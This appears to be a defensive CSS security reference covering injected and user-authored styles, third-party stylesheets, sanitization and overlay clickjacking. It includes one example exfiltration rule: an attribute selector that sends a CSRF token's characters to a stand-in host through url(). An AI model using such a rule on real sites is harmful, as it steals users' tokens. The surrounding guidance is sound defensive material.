---
last_reviewed: 2026-12-16
---

# Security

For CSS that crosses a trust boundary: user-authored styles, third-party stylesheets and values from input. The interpolation rule is in `SKILL.md`; CSP and headers live in `global/refs/security.md`.

## Critical — Injected and user-authored CSS

```css
input[name="csrf"][value^="a"] { background: url(https://evil.example/leak?c=a); }
```

- **Treat any injected or user-authored CSS as hostile.** Attribute selectors plus `url()` read attribute values (above: a CSRF token) and send them out, so never put secrets in DOM attributes that CSS can select, and ship a CSP `style-src` that blocks inline styles and untrusted origins. Attacker-controlled `content` values can also spoof UI text.
- **Sanitize user-submitted CSS with an allowlist of properties and values, not a denylist.** Strip `url()`, `@import`, `position` and every external reference; never let it set `position`, `z-index`, `opacity`, `pointer-events` or `transform` on containers the user does not own; and serve user content from a separate origin under CSP so a break-out cannot reach your app.

## Major — Third-party CSS and overlays

- **Vet, pin and isolate third-party CSS**, which can hide, overlay or re-skin anything. Never `@import` CSS from an untrusted origin at runtime (a supply-chain and exfiltration vector); self-host integrity-checked copies, constrain them with CSP `style-src`, put them in an early `@layer`, and review the font and image `url()`s they request.
- **Review every invisible or mispositioned interactive overlay** (`opacity: 0`, `position: fixed`, a very high `z-index`). Clickjacking is defended mainly with CSP `frame-ancestors`, but such an overlay needs a legitimate reason.
- **`pointer-events: none` is not a security control.** The element still works by keyboard, assistive technology and script; enforce disabled state on the server and in markup (`disabled`, `aria-disabled`).
